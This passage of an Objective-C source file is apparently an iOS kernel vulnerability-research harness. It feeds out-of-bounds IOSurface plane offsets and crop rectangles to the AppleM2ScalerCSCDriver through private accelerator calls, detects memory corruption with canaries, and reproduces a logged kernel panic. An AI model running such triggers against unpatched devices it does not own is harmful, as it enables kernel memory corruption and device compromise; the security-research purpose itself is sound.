// scaler_trigger.mm
//
// iOS 27.0.1 / 27.2 AppleM2ScalerCSCDriver IOSurface region-validation probe.
//
// Purpose: exercise the pre-27.3 code paths that lack
//   - offset-aware tile/metadata bounds checks in validateCompressedTileBuffers
//   - validateBufferRegions (region offset + yOffset rows vs plane limit)
//
// The IOSurfaceAccelerator framework is private; it is loaded with dlopen so the
// binary still links without private SDK headers.
//
// Run only on a device you own. Expect kernel panics while fuzzing.

#import "scaler_trigger.h"
#import <Foundation/Foundation.h>
#import <CoreFoundation/CoreFoundation.h>
#import <CoreGraphics/CoreGraphics.h>
#import <IOKit/IOKitLib.h>
#import <dispatch/dispatch.h>
#import <dlfcn.h>
#import <mach/mach.h>
#import <unistd.h>
#import <stdint.h>
#import <stdio.h>
#import <stdarg.h>
#import <string.h>

typedef struct __IOSurface *IOSurfaceRef;
typedef struct __IOSurfaceAccelerator *IOSurfaceAcceleratorRef;

typedef IOSurfaceRef (*IOSurfaceCreateFn)(CFDictionaryRef);
typedef void *(*IOSurfaceGetBaseAddressFn)(IOSurfaceRef);
typedef IOReturn (*IOSurfaceLockFn)(IOSurfaceRef, uint32_t, uint32_t *);
typedef IOReturn (*IOSurfaceUnlockFn)(IOSurfaceRef, uint32_t, uint32_t *);

static IOSurfaceCreateFn gIOSurfaceCreate = NULL;
static IOSurfaceGetBaseAddressFn gIOSurfaceGetBaseAddress = NULL;
static IOSurfaceLockFn gIOSurfaceLock = NULL;
static IOSurfaceUnlockFn gIOSurfaceUnlock = NULL;

typedef IOReturn (*IOSurfaceAcceleratorCreateFn)(CFAllocatorRef, CFDictionaryRef, IOSurfaceAcceleratorRef *);
typedef IOReturn (*IOSurfaceAcceleratorTransformFn)(IOSurfaceAcceleratorRef, IOSurfaceRef, IOSurfaceRef,
                                                     CFDictionaryRef, void *, void *, void *, uint32_t *);

static IOSurfaceAcceleratorCreateFn gCreate = NULL;
static IOSurfaceAcceleratorTransformFn gTransform = NULL;

typedef void (*IOSurfaceAcceleratorCompletionCallback)(void *refcon, IOReturn status, void *refcon2);
typedef struct {
    IOSurfaceAcceleratorCompletionCallback callback;
    void *refcon;
    void *refcon2;
} IOSurfaceAcceleratorCompletion;

static dispatch_semaphore_t gCompletionSem = NULL;
static IOSurfaceAcceleratorCompletion gCompletion;

static volatile IOReturn gCompletionStatus = kIOReturnSuccess;

static void completion_cb(void *refcon, IOReturn status, void *refcon2) {
    (void)refcon; (void)refcon2;
    gCompletionStatus = status;
    if (gCompletionSem) dispatch_semaphore_signal(gCompletionSem);
}

static BOOL load_iosurface(void) {
    if (gIOSurfaceCreate) return YES;
    const char *paths[] = {
        "/System/Library/Frameworks/IOSurface.framework/IOSurface",
        "/System/Library/PrivateFrameworks/IOSurface.framework/IOSurface",
        "IOSurface.framework/IOSurface",
    };
    void *h = NULL;
    for (size_t i = 0; i < sizeof(paths)/sizeof(paths[0]); i++) {
        h = dlopen(paths[i], RTLD_NOW);
        if (h) break;
    }
    if (!h) {
        fprintf(stderr, "[-] dlopen IOSurface: %s\n", dlerror());
        return NO;
    }
    gIOSurfaceCreate = (IOSurfaceCreateFn)dlsym(h, "IOSurfaceCreate");
    gIOSurfaceGetBaseAddress = (IOSurfaceGetBaseAddressFn)dlsym(h, "IOSurfaceGetBaseAddress");
    gIOSurfaceLock = (IOSurfaceLockFn)dlsym(h, "IOSurfaceLock");
    gIOSurfaceUnlock = (IOSurfaceUnlockFn)dlsym(h, "IOSurfaceUnlock");
    if (!gIOSurfaceCreate || !gIOSurfaceGetBaseAddress || !gIOSurfaceLock || !gIOSurfaceUnlock) {
        fprintf(stderr, "[-] dlsym IOSurface functions failed: create=%p base=%p lock=%p unlock=%p\n",
                gIOSurfaceCreate, gIOSurfaceGetBaseAddress, gIOSurfaceLock, gIOSurfaceUnlock);
        return NO;
    }
    return YES;
}

static BOOL load_accelerator(void) {
    if (gCreate && gTransform) return YES;
    const char *paths[] = {
        "/System/Library/PrivateFrameworks/IOSurfaceAccelerator.framework/IOSurfaceAccelerator",
        "/System/Library/Frameworks/IOSurfaceAccelerator.framework/IOSurfaceAccelerator",
        "IOSurfaceAccelerator.framework/IOSurfaceAccelerator",
    };
    void *h = NULL;
    for (size_t i = 0; i < sizeof(paths)/sizeof(paths[0]); i++) {
        h = dlopen(paths[i], RTLD_NOW);
        if (h) break;
    }
    if (!h) {
        fprintf(stderr, "[-] dlopen IOSurfaceAccelerator: %s\n", dlerror());
        return NO;
    }
    gCreate = (IOSurfaceAcceleratorCreateFn)dlsym(h, "IOSurfaceAcceleratorCreate");
    gTransform = (IOSurfaceAcceleratorTransformFn)dlsym(h, "IOSurfaceAcceleratorTransformSurface");
    if (!gCreate || !gTransform) {
        fprintf(stderr, "[-] dlsym: create=%p transform=%p\n", gCreate, gTransform);
        return NO;
    }
    return YES;
}

static IOSurfaceRef make_surface(uint32_t w, uint32_t h, uint32_t fmt, size_t alloc,
                                 NSDictionary *extra_top, NSArray *plane_info) {
    NSMutableDictionary *d = [NSMutableDictionary dictionary];
    d[@"IOSurfaceWidth"] = @(w);
    d[@"IOSurfaceHeight"] = @(h);
    d[@"IOSurfaceBytesPerRow"] = @(w * 4);
    d[@"IOSurfaceAllocSize"] = @(alloc);
    d[@"IOSurfacePixelFormat"] = @(fmt);
    if (plane_info) d[@"IOSurfacePlaneInfo"] = plane_info;
    if (extra_top) [d addEntriesFromDictionary:extra_top];
    IOSurfaceRef s = gIOSurfaceCreate((__bridge CFDictionaryRef)d);
    if (!s) fprintf(stderr, "[-] IOSurfaceCreate failed w=%u h=%u fmt=%c%c%c%c alloc=%zu\n",
                    w, h, (fmt >> 24) & 0xff, (fmt >> 16) & 0xff, (fmt >> 8) & 0xff, fmt & 0xff, alloc);
    return s;
}

static NSDictionary *plane_dict(uint32_t w, uint32_t h, uint32_t bpr, uint64_t off, uint64_t size) {
    return @{
        @"IOSurfacePlaneWidth": @(w),
        @"IOSurfacePlaneHeight": @(h),
        @"IOSurfacePlaneBytesPerRow": @(bpr),
        @"IOSurfacePlaneOffset": @(off),
        @"IOSurfacePlaneSize": @(size),
    };
}

// Compressed/tiled plane using the real private keys from IOSurface.
static NSDictionary *plane_dict_compressed(uint32_t w, uint32_t h, uint32_t bpr,
                                           uint64_t dataOff, uint64_t headerOff,
                                           uint64_t size) {
    return @{
        @"IOSurfacePlaneWidth": @(w),
        @"IOSurfacePlaneHeight": @(h),
        @"IOSurfacePlaneBytesPerRow": @(bpr),
        @"IOSurfacePlaneOffset": @0,
        @"IOSurfacePlaneSize": @(size),
        @"IOSurfacePlaneCompressedTileDataRegionOffset": @(dataOff),
        @"IOSurfacePlaneCompressedTileHeaderRegionOffset": @(headerOff),
        @"IOSurfacePlaneBytesPerRowOfTileData": @(bpr),
        @"IOSurfacePlaneBytesPerTileData": @(bpr),
        @"IOSurfacePlaneCompressedTileWidth": @16,
        @"IOSurfacePlaneCompressedTileHeight": @16,
        @"IOSurfacePlaneWidthInCompressedTiles": @(w / 16),
        @"IOSurfacePlaneHeightInCompressedTiles": @(h / 16),
        @"IOSurfacePlaneCompressionType": @"kIOSurfaceCompressionTypeInterchange",
    };
}

// Crop-rectangle layout guesses. pCropRectangles is a raw pointer in the SPI, so
// try the common packing variants.
typedef struct { CGRect src; CGRect dst; } CropCGRect2;                 // 64 bytes
typedef struct { uint32_t sx, sy, sw, sh, dx, dy, dw, dh; } CropU32_8;   // 32 bytes
typedef struct { int64_t  sx, sy, sw, sh, dx, dy, dw, dh; } CropI64_8;   // 64 bytes
typedef struct { uint32_t x, y, w, h; } CropU32_4;                       // 16 bytes

static NSString *documents_path(NSString *name) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (docs.count == 0) return nil;
    return [docs[0] stringByAppendingPathComponent:name];
}

static void append_case_line(const char *fmt, ...) {
    @autoreleasepool {
        NSString *path = documents_path(@"cases.log");
        if (!path) return;
        FILE *f = fopen(path.fileSystemRepresentation, "a");
        if (!f) return;
        va_list ap;
        va_start(ap, fmt);
        vfprintf(f, fmt, ap);
        va_end(ap);
        fflush(f);
        fsync(fileno(f));
        fclose(f);
    }
}

static void mark_case(const char *tag, const char *layout, int64_t off,
                      uint32_t alloc, uint32_t bpr, uint32_t rows) {
    @autoreleasepool {
        NSString *path = documents_path(@"last_case.txt");
        if (!path) return;
        FILE *f = fopen(path.fileSystemRepresentation, "w");
        if (!f) return;
        fprintf(f, "%s %s off=0x%llx alloc=0x%x bpr=0x%x rows=%u\n",
                tag, layout, (unsigned long long)off, alloc, bpr, rows);
        fflush(f);
        fsync(fileno(f));
        fclose(f);
    }
    append_case_line("start %s %s off=0x%llx alloc=0x%x bpr=0x%x rows=%u\n",
                     tag, layout, (unsigned long long)off, alloc, bpr, rows);
}

static void log_both(const char *fmt, ...) {
    char buf[1024];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    fprintf(stderr, "%s\n", buf);
    fflush(stderr);
    NSLog(@"%s", buf);
    append_case_line("%s\n", buf);
}

static void log_case(const char *tag, const char *layout, int64_t off, uint32_t alloc,
                     uint32_t bpr, uint32_t mb_rows, IOReturn kr, uint32_t cmd) {
    log_both("[case] %s layout=%s off=0x%llx alloc=0x%x bpr=0x%x rows=%u -> kr=0x%x cmd=%u",
             tag, layout, (unsigned long long)off, alloc, bpr, mb_rows, kr, cmd);
}

#define CANARY_COUNT 64
#define CANARY_BYTES 0x4000
static IOSurfaceRef gCanaries[CANARY_COUNT];
static uint32_t gCanaryPatterns[CANARY_COUNT];

static BOOL canaries_init(void) {
    for (int i = 0; i < CANARY_COUNT; i++) {
        gCanaries[i] = make_surface(64, 64, 'BGRA', CANARY_BYTES, nil, nil);
        if (!gCanaries[i]) return NO;
        gCanaryPatterns[i] = 0xCAFEB000u + (uint32_t)i;
        IOReturn lk = gIOSurfaceLock(gCanaries[i], 0, NULL);
        if (lk != kIOReturnSuccess) {
            fprintf(stderr, "[-] canary %d lock 0x%x\n", i, lk);
            continue;
        }
        uint32_t *p = (uint32_t *)gIOSurfaceGetBaseAddress(gCanaries[i]);
        if (p) {
            for (size_t j = 0; j < CANARY_BYTES / 4; j++) p[j] = gCanaryPatterns[i];
        }
        gIOSurfaceUnlock(gCanaries[i], 0, NULL);
    }
    return YES;
}

static int canaries_check(void) {
    int changed = 0;
    for (int i = 0; i < CANARY_COUNT; i++) {
        if (!gCanaries[i]) continue;
        IOReturn lk = gIOSurfaceLock(gCanaries[i], 0, NULL);
        if (lk != kIOReturnSuccess) continue;
        uint32_t *p = (uint32_t *)gIOSurfaceGetBaseAddress(gCanaries[i]);
        if (p) {
            for (size_t j = 0; j < CANARY_BYTES / 4; j++) {
                if (p[j] != gCanaryPatterns[i]) {
                    append_case_line("canary %d changed at byte 0x%zx: 0x%08x -> 0x%08x\n",
                                     i, j * 4, gCanaryPatterns[i], p[j]);
                    changed++;
                    break;
                }
            }
        }
        gIOSurfaceUnlock(gCanaries[i], 0, NULL);
    }
    return changed;
}

static void canaries_release(void) {
    for (int i = 0; i < CANARY_COUNT; i++) {
        if (gCanaries[i]) {
            CFRelease(gCanaries[i]);
            gCanaries[i] = NULL;
        }
    }
}

static void fill_surface_pattern(IOSurfaceRef s, uint32_t pattern, size_t bytes) {
    IOReturn lk = gIOSurfaceLock(s, 0, NULL);
    if (lk != kIOReturnSuccess) return;
    uint32_t *p = (uint32_t *)gIOSurfaceGetBaseAddress(s);
    if (p) for (size_t i = 0; i < bytes / 4; i++) p[i] = pattern;
    gIOSurfaceUnlock(s, 0, NULL);
}

static int scan_surface_pattern(IOSurfaceRef s, uint32_t pattern, size_t bytes, size_t *first) {
    int changed = 0;
    *first = 0;
    IOReturn lk = gIOSurfaceLock(s, 0, NULL);
    if (lk != kIOReturnSuccess) return 0;
    uint32_t *p = (uint32_t *)gIOSurfaceGetBaseAddress(s);
    if (p) {
        for (size_t i = 0; i < bytes / 4; i++) {
            if (p[i] != pattern) {
                if (!changed) *first = i * 4;
                changed++;
            }
        }
    }
    gIOSurfaceUnlock(s, 0, NULL);
    return changed;
}

static IOReturn call_transform(IOSurfaceAcceleratorRef acc, IOSurfaceRef src, IOSurfaceRef dst,
                               void *crop, uint32_t *cmd) {
    if (!gCompletionSem) gCompletionSem = dispatch_semaphore_create(0);
    // Drain any signal left over by a previous call whose wait timed out, then
    // arm a sentinel: the callback overwrites it with the real transform status.
    while (dispatch_semaphore_wait(gCompletionSem, DISPATCH_TIME_NOW) == 0) {}
    gCompletionStatus = (IOReturn)0x7FFFFFFF;

    NSDictionary *opts = @{};
    // completion = NULL makes the SPI synchronous. Passing a completion struct
    // returns 0x0 at submit and then never calls back (measmed on 24A446 for
    // every rect layout), which made every earlier "kr" meaningless.
    IOReturn kr = gTransform(acc, src, dst, (__bridge CFDictionaryRef)opts, crop,
                             NULL, NULL, cmd);
    return kr;
}

static IOReturn call_transform_safe(IOSurfaceAcceleratorRef acc, IOSurfaceRef src, IOSurfaceRef dst,
                                    uint32_t *cmd) {
    CropU32_8 crop = { 0, 0, 32, 32, 0, 0, 16, 16 };
    mark_case("safe", "u32_8", 0, 0, 0, 0);
    return call_transform(acc, src, dst, &crop, cmd);
}

static void probe_crop_offsets(IOSurfaceAcceleratorRef acc, IOSurfaceRef src, IOSurfaceRef dst) {
    const int64_t offsets[] = { 0, 0x40, 0x100, 0x1000, 0x100000, 0x7fffffff };
    uint32_t cmd = 0;

    for (size_t i = 0; i < sizeof(offsets)/sizeof(offsets[0]); i++) {
        int64_t o = offsets[i];

        CropCGRect2 a;
        a.src = CGRectMake(0, (CGFloat)o, 32, 32);
        a.dst = CGRectMake(0, 0, 16, 16);
        mark_case("crop", "CGRect2 src.y", o, 0, 0, 0);
        IOReturn kr = call_transform(acc, src, dst, &a, &cmd);
        log_case("crop", "CGRect2 src.y", o, 0, 0, 0, kr, cmd);

        CropU32_8 b = { 0, (uint32_t)o, 32, 32, 0, 0, 16, 16 };
        mark_case("crop", "u32_8 sy", o, 0, 0, 0);
        kr = call_transform(acc, src, dst, &b, &cmd);
        log_case("crop", "u32_8 sy", o, 0, 0, 0, kr, cmd);

        CropI64_8 c = { 0, o, 32, 32, 0, 0, 16, 16 };
        mark_case("crop", "i64_8 sy", o, 0, 0, 0);
        kr = call_transform(acc, src, dst, &c, &cmd);
        log_case("crop", "i64_8 sy", o, 0, 0, 0, kr, cmd);

        CropU32_4 r[2] = { { 0, (uint32_t)o, 32, 32 }, { 0, 0, 16, 16 } };
        mark_case("crop", "u32_4[2] y", o, 0, 0, 0);
        kr = call_transform(acc, src, dst, r, &cmd);
        log_case("crop", "u32_4[2] y", o, 0, 0, 0, kr, cmd);

        CropU32_8 d = { 0, 0, 32, 32, 0, (uint32_t)o, 16, 16 };
        mark_case("crop", "u32_8 dy", o, 0, 0, 0);
        kr = call_transform(acc, src, dst, &d, &cmd);
        log_case("crop", "u32_8 dy", o, 0, 0, 0, kr, cmd);
    }
}

static void probe_crop_cgrect_targeted(IOSurfaceAcceleratorRef acc, IOSurfaceRef src, IOSurfaceRef dst) {
    // Walk every 32/64-bit field of the three integer crop layouts.
    // Use a 2 MB patterned destination so the write address is visible even
    // when it moves far outside the logical 16x16 crop.
    const uint32_t values[] = { 0x1, 0x4, 0x10, 0x40, 0x100 };
    const uint32_t pattern = 0xDEADBEEFu;
    const size_t src_big_bytes = 1024 * 1024 * 4;
    const size_t dst_big_bytes = 512 * 512 * 4;
    uint32_t cmd = 0;

    IOSurfaceRef bigSrc = make_surface(1024, 1024, 'BGRA', src_big_bytes, nil, nil);
    IOSurfaceRef bigDst = make_surface(512, 512, 'BGRA', dst_big_bytes, nil, nil);
    if (!bigSrc || !bigDst) {
        fprintf(stderr, "[-] big surfaces create failed\n");
        if (bigSrc) CFRelease(bigSrc);
        if (bigDst) CFRelease(bigDst);
        return;
    }

    for (size_t vi = 0; vi < sizeof(values)/sizeof(values[0]); vi++) {
        uint32_t v = values[vi];

        for (int f = 0; f < 8; f++) {
            CropU32_8 a = { 0, 0, 32, 32, 0, 0, 16, 16 };
            ((uint32_t *)&a)[f] = v;
            char layout[32];
            snprintf(layout, sizeof(layout), "u32_8 f%d", f);
            mark_case("field", layout, v, 0, 0, 0);
            fill_surface_pattern(bigDst, pattern, dst_big_bytes);
            IOReturn kr = call_transform(acc, bigSrc, bigDst, &a, &cmd);
            log_case("field", layout, v, 0, 0, 0, kr, cmd);
            size_t first = 0;
            int changed = scan_surface_pattern(bigDst, pattern, dst_big_bytes, &first);
            append_case_line("bigdst %s val=0x%x first=0x%zx changed=%d\n",
                             layout, v, first, changed);
        }

        for (int f = 0; f < 8; f++) {
            CropI64_8 a = { 0, 0, 32, 32, 0, 0, 16, 16 };
            ((int64_t *)&a)[f] = (int64_t)v;
            char layout[32];
            snprintf(layout, sizeof(layout), "i64_8 f%d", f);
            mark_case("field", layout, v, 0, 0, 0);
            fill_surface_pattern(bigDst, pattern, dst_big_bytes);
            IOReturn kr = call_transform(acc, bigSrc, bigDst, &a, &cmd);
            log_case("field", layout, v, 0, 0, 0, kr, cmd);
            size_t first = 0;
            int changed = scan_surface_pattern(bigDst, pattern, dst_big_bytes, &first);
            append_case_line("bigdst %s val=0x%x first=0x%zx changed=%d\n",
                             layout, v, first, changed);
        }

        for (int f = 0; f < 8; f++) {
            CropU32_4 a[2] = { { 0, 0, 32, 32 }, { 0, 0, 16, 16 } };
            ((uint32_t *)a)[f] = v;
            char layout[32];
            snprintf(layout, sizeof(layout), "u32_4x2 f%d", f);
            mark_case("field", layout, v, 0, 0, 0);
            fill_surface_pattern(bigDst, pattern, dst_big_bytes);
            IOReturn kr = call_transform(acc, bigSrc, bigDst, a, &cmd);
            log_case("field", layout, v, 0, 0, 0, kr, cmd);
            size_t first = 0;
            int changed = scan_surface_pattern(bigDst, pattern, dst_big_bytes, &first);
            append_case_line("bigdst %s val=0x%x first=0x%zx changed=%d\n",
                             layout, v, first, changed);
        }
    }

    CFRelease(bigSrc);
    CFRelease(bigDst);
    (void)dst;
}

static void probe_tile_offsets(IOSurfaceAcceleratorRef acc, IOSurfaceRef src) {
    const uint32_t allocs[]   = { 0x1000, 0x2000, 0x4000 };
    const uint32_t bprs[]     = { 0x40, 0x100, 0x200 };
    const uint32_t rows[]     = { 8, 16, 32 };
    const uint64_t ends[]     = { 0, 0x100, 0x200, 0x400 };

    for (size_t ai = 0; ai < sizeof(allocs)/sizeof(allocs[0]); ai++) {
        for (size_t bi = 0; bi < sizeof(bprs)/sizeof(bprs[0]); bi++) {
            for (size_t ri = 0; ri < sizeof(rows)/sizeof(rows[0]); ri++) {
                uint32_t alloc = allocs[ai];
                uint32_t bpr = bprs[bi];
                uint32_t mb_rows = rows[ri];
                uint64_t extent = (uint64_t)bpr * mb_rows;
                // PlaneSize deliberately passes the old "size >= stride*rows" check.
                uint64_t plane_size = extent;
                for (size_t ei = 0; ei < sizeof(ends)/sizeof(ends[0]); ei++) {
                    if (ends[ei] > alloc) continue;
                    uint64_t tile_off = alloc - ends[ei];
                    uint64_t meta_off = alloc - ends[ei];

                    NSDictionary *plane = plane_dict(64, mb_rows, bpr, tile_off, plane_size);
                    NSArray *planes = @[ plane ];

                    // Try the private compression/address-format spellings seen in the kext.
                    NSArray *extras = @[
                        @{ @"IOSurfaceAddressFormat": @"kIOSurfaceAddressFormatTiled" },
                        @{ @"IOSurfaceAddressFormat": @1 },
                        @{ @"kIOSurfaceAddressFormatTiled": @YES },
                        @{ @"IOSurfaceCompressionType": @"kIOSurfaceCompressionTypeAGX" },
                        @{ @"IOSurfaceAddressFormat": @"kIOSurfaceAddressFormatTiled",
                           @"IOSurfaceCompressionType": @"kIOSurfaceCompressionTypeAGX" },
                        @{ @"IOSurfaceAddressFormat": @"kIOSurfaceAddressFormatInterchangeTiled",
                           @"IOSurfaceCompressionType": @"kIOSurfaceCompressionTypeInterchange" },
                    ];

                    for (size_t xi = 0; xi < [extras count]; xi++) {
                        IOSurfaceRef dst = make_surface(64, mb_rows, 'BGRA', alloc, extras[xi], planes);
                        if (!dst) continue;
                        uint32_t cmd = 0;
                        CropU32_8 crop = { 0, 0, 64, mb_rows, 0, 0, 32, 16 };
                        mark_case("tile", "compressed-plane", (int64_t)tile_off, alloc, bpr, mb_rows);
                        IOReturn kr = call_transform(acc, src, dst, &crop, &cmd);
                        log_case("tile", "compressed-plane", (int64_t)tile_off, alloc, bpr, mb_rows, kr, cmd);
                        (void)meta_off;
                        CFRelease(dst);
                    }
                }
            }
        }
    }
}

static void probe_tile_targeted(IOSurfaceAcceleratorRef acc, IOSurfaceRef src) {
    // High-risk combos: plane extent (pitch * macroblock rows) is larger than
    // the IOSurface allocation, and the tile offset pushes it further past the end.
    const uint32_t allocs[] = { 0x4000 };
    const uint64_t ends[]   = { 0x100, 0x200, 0x400, 0x800 };
    const uint32_t bpr = 0x200;
    const uint32_t rows = 32;
    const uint64_t extent = (uint64_t)bpr * rows;
    uint32_t cmd = 0;

    NSArray *extras = @[
        @{ @"IOSurfaceAddressFormat": @"kIOSurfaceAddressFormatTiled" },
        @{ @"IOSurfaceAddressFormat": @1 },
        @{ @"kIOSurfaceAddressFormatTiled": @YES },
        @{ @"IOSurfaceCompressionType": @"kIOSurfaceCompressionTypeAGX" },
        @{ @"IOSurfaceAddressFormat": @"kIOSurfaceAddressFormatTiled",
           @"IOSurfaceCompressionType": @"kIOSurfaceCompressionTypeAGX" },
        @{ @"IOSurfaceAddressFormat": @"kIOSurfaceAddressFormatInterchangeTiled",
           @"IOSurfaceCompressionType": @"kIOSurfaceCompressionTypeInterchange" },
    ];

    for (size_t ai = 0; ai < sizeof(allocs)/sizeof(allocs[0]); ai++) {
        for (size_t ei = 0; ei < sizeof(ends)/sizeof(ends[0]); ei++) {
            uint32_t alloc = allocs[ai];
            if (ends[ei] > alloc) continue;
            uint64_t tile_off = alloc - ends[ei];

            for (size_t xi = 0; xi < [extras count]; xi++) {
                mark_case("tile2", "compressed-plane", (int64_t)tile_off, alloc, bpr, rows);
                NSDictionary *plane = plane_dict(64, rows, bpr, tile_off, extent);
                IOSurfaceRef dst = make_surface(64, rows, 'BGRA', alloc, extras[xi], @[ plane ]);
                if (!dst) {
                    log_both("tile2 surface fail off=0x%llx alloc=0x%x bpr=0x%x rows=%u extra=%zu",
                             (unsigned long long)tile_off, alloc, bpr, rows, xi);
                    continue;
                }
                CropU32_8 crop = { 0, 0, 64, rows, 0, 0, 32, 16 };
                IOReturn kr = call_transform(acc, src, dst, &crop, &cmd);
                log_case("tile2", "compressed-plane", (int64_t)tile_off, alloc, bpr, rows, kr, cmd);
                CFRelease(dst);
            }
        }
    }
}

int run_scaler_probe(int full) {
    BOOL ios_ok = load_iosurface();
    BOOL acc_ok = load_accelerator();
    if (!ios_ok || !acc_ok) {
        log_both("init fail iosurface=%d accelerator=%d", ios_ok, acc_ok);
        return -1;
    }

    IOSurfaceAcceleratorRef acc = NULL;
    IOReturn kr = gCreate(kCFAllocatorDefault, NULL, &acc);
    if (kr != kIOReturnSuccess || !acc) {
        log_both("accelerator create fail kr=0x%x acc=%p", kr, acc);
        return -1;
    }

    // Normal BGRA source/destination for the crop-rectangle vector.
    IOSurfaceRef src = make_surface(64, 64, 'BGRA', 64 * 64 * 4, nil, nil);
    IOSurfaceRef dst = make_surface(32, 32, 'BGRA', 32 * 32 * 4, nil, nil);
    if (!src || !dst) {
        log_both("base surface create fail src=%p dst=%p", src, dst);
        if (src) CFRelease(src);
        if (dst) CFRelease(dst);
        return -1;
    }

    if (full == 0) {
        IOReturn safe = kIOReturnError;
        for (int attempt = 0; attempt < 5; attempt++) {
            uint32_t cmd = 0;
            safe = call_transform_safe(acc, src, dst, &cmd);
            log_case("safe", "u32_8", 0, 0, 0, 0, safe, cmd);
            if (safe == kIOReturnSuccess) break;
            usleep(300000);
        }
        CFRelease(src);
        CFRelease(dst);
        return (safe == kIOReturnSuccess) ? 0 : -1;
    }

    if (full == 1) {
        fprintf(stderr, "[*] starting targeted CGRect probe\n");
        probe_crop_cgrect_targeted(acc, src, dst);
        CFRelease(src);
        CFRelease(dst);
        fprintf(stderr, "[*] targeted done\n");
        return 0;
    }

    if (full == 3) {
        fprintf(stderr, "[*] starting targeted tile probe\n");
        probe_tile_targeted(acc, src);
        CFRelease(src);
        CFRelease(dst);
        fprintf(stderr, "[*] tile targeted done\n");
        return 0;
    }

    fprintf(stderr, "[*] starting crop-offset probe\n");
    probe_crop_offsets(acc, src, dst);

    fprintf(stderr, "[*] starting tile-offset probe\n");
    probe_tile_offsets(acc, src);

    CFRelease(src);
    CFRelease(dst);
    fprintf(stderr, "[*] done\n");
    return 0;
}

// Targeted single-case probe: reproduce the full-matrix crash without running
// the whole 2-minute matrix. Returns the IOReturn, or -1 if setup failed.
int run_scaler_case(uint32_t alloc, uint64_t off, uint32_t bpr, uint32_t rows, int extra) {
    if (!load_iosurface() || !load_accelerator()) return -1;

    IOSurfaceAcceleratorRef acc = NULL;
    IOReturn kr = gCreate(kCFAllocatorDefault, NULL, &acc);
    if (kr != kIOReturnSuccess || !acc) {
        log_both("repro: accelerator create fail kr=0x%x acc=%p", kr, acc);
        return -1;
    }

    IOSurfaceRef src = make_surface(64, 64, 'BGRA', 64 * 64 * 4, nil, nil);
    if (!src) {
        log_both("repro: src surface fail");
        CFRelease(acc);
        return -1;
    }

    NSArray *extras = @[
        @{ @"IOSurfaceAddressFormat": @"kIOSurfaceAddressFormatTiled" },
        @{ @"IOSurfaceAddressFormat": @1 },
        @{ @"kIOSurfaceAddressFormatTiled": @YES },
        @{ @"IOSurfaceCompressionType": @"kIOSurfaceCompressionTypeAGX" },
        @{ @"IOSurfaceAddressFormat": @"kIOSurfaceAddressFormatTiled",
           @"IOSurfaceCompressionType": @"kIOSurfaceCompressionTypeAGX" },
        @{ @"IOSurfaceAddressFormat": @"kIOSurfaceAddressFormatInterchangeTiled",
           @"IOSurfaceCompressionType": @"kIOSurfaceCompressionTypeInterchange" },
    ];
    if (extra < 0 || extra >= (int)extras.count) extra = 0;

    uint64_t extent = (uint64_t)bpr * rows;
    NSDictionary *plane = plane_dict(64, rows, bpr, off, extent);
    IOSurfaceRef dst = make_surface(64, rows, 'BGRA', alloc, extras[extra], @[ plane ]);
    if (!dst) {
        log_both("repro: dst surface fail off=0x%llx alloc=0x%x bpr=0x%x rows=%u extra=%d",
                 (unsigned long long)off, alloc, bpr, rows, extra);
        CFRelease(src);
        CFRelease(acc);
        return -1;
    }

    CropU32_8 crop = { 0, 0, 64, rows, 0, 0, 32, 16 };
    uint32_t cmd = 0;
    mark_case("repro", "compressed-plane", (int64_t)off, alloc, bpr, rows);
    kr = call_transform(acc, src, dst, &crop, &cmd);
    log_case("repro", "compressed-plane", (int64_t)off, alloc, bpr, rows, kr, cmd);

    CFRelease(dst);
    CFRelease(src);
    CFRelease(acc);
    return (int)kr;
}

// Targeted crop/region case. The full-matrix panic (DVA 0x10000004000) is in
// this family, not necessarily in the compressed-tile family.
int run_scaler_crop_case(int64_t off, int layout) {
    if (!load_iosurface() || !load_accelerator()) return -1;

    IOSurfaceAcceleratorRef acc = NULL;
    IOReturn kr = gCreate(kCFAllocatorDefault, NULL, &acc);
    if (kr != kIOReturnSuccess || !acc) {
        log_both("crop_repro: accelerator create fail kr=0x%x", kr);
        return -1;
    }

    IOSurfaceRef src = make_surface(64, 64, 'BGRA', 64 * 64 * 4, nil, nil);
    IOSurfaceRef dst = make_surface(32, 32, 'BGRA', 32 * 32 * 4, nil, nil);
    if (!src || !dst) {
        log_both("crop_repro: surface fail src=%p dst=%p", src, dst);
        if (src) CFRelease(src);
        if (dst) CFRelease(dst);
        CFRelease(acc);
        return -1;
    }

    uint32_t cmd = 0;
    const char *name = "u32_8 sy";
    if (layout == 0) {
        CropU32_8 crop = { 0, (uint32_t)off, 32, 32, 0, 0, 16, 16 };
        mark_case("crop_repro", name, off, 0, 0, 0);
        kr = call_transform(acc, src, dst, &crop, &cmd);
    } else if (layout == 1) {
        name = "u32_8 dy";
        CropU32_8 crop = { 0, 0, 32, 32, 0, (uint32_t)off, 16, 16 };
        mark_case("crop_repro", name, off, 0, 0, 0);
        kr = call_transform(acc, src, dst, &crop, &cmd);
    } else if (layout == 2) {
        name = "CGRect2 src.y";
        CropCGRect2 crop;
        crop.src = CGRectMake(0, (CGFloat)off, 32, 32);
        crop.dst = CGRectMake(0, 0, 16, 16);
        mark_case("crop_repro", name, off, 0, 0, 0);
        kr = call_transform(acc, src, dst, &crop, &cmd);
    } else {
        name = "u32_4[2] y";
        CropU32_4 crop[2] = { { 0, (uint32_t)off, 32, 32 }, { 0, 0, 16, 16 } };
        mark_case("crop_repro", name, off, 0, 0, 0);
        kr = call_transform(acc, src, dst, crop, &cmd);
    }

    log_case("crop_repro", name, off, 0, 0, 0, kr, cmd);
    CFRelease(dst);
    CFRelease(src);
    CFRelease(acc);
    return (int)kr;
}

// Sweep with ONE accelerator instance, matching probe_crop_offsets. The
// per-case create/teardown path returns kIOReturnBadArgument on every call
// because the accelerator is not warmed up; the full-matrix panic only happens
// when the same accelerator is reused across the matrix.
int run_scaler_crop_sweep(const int64_t *offsets, int count) {
    if (!load_iosurface() || !load_accelerator()) return -1;

    IOSurfaceAcceleratorRef acc = NULL;
    IOReturn kr = gCreate(kCFAllocatorDefault, NULL, &acc);
    if (kr != kIOReturnSuccess || !acc) {
        log_both("crop_sweep: accelerator create fail kr=0x%x", kr);
        return -1;
    }

    IOSurfaceRef src = make_surface(64, 64, 'BGRA', 64 * 64 * 4, nil, nil);
    IOSurfaceRef dst = make_surface(32, 32, 'BGRA', 32 * 32 * 4, nil, nil);
    if (!src || !dst) {
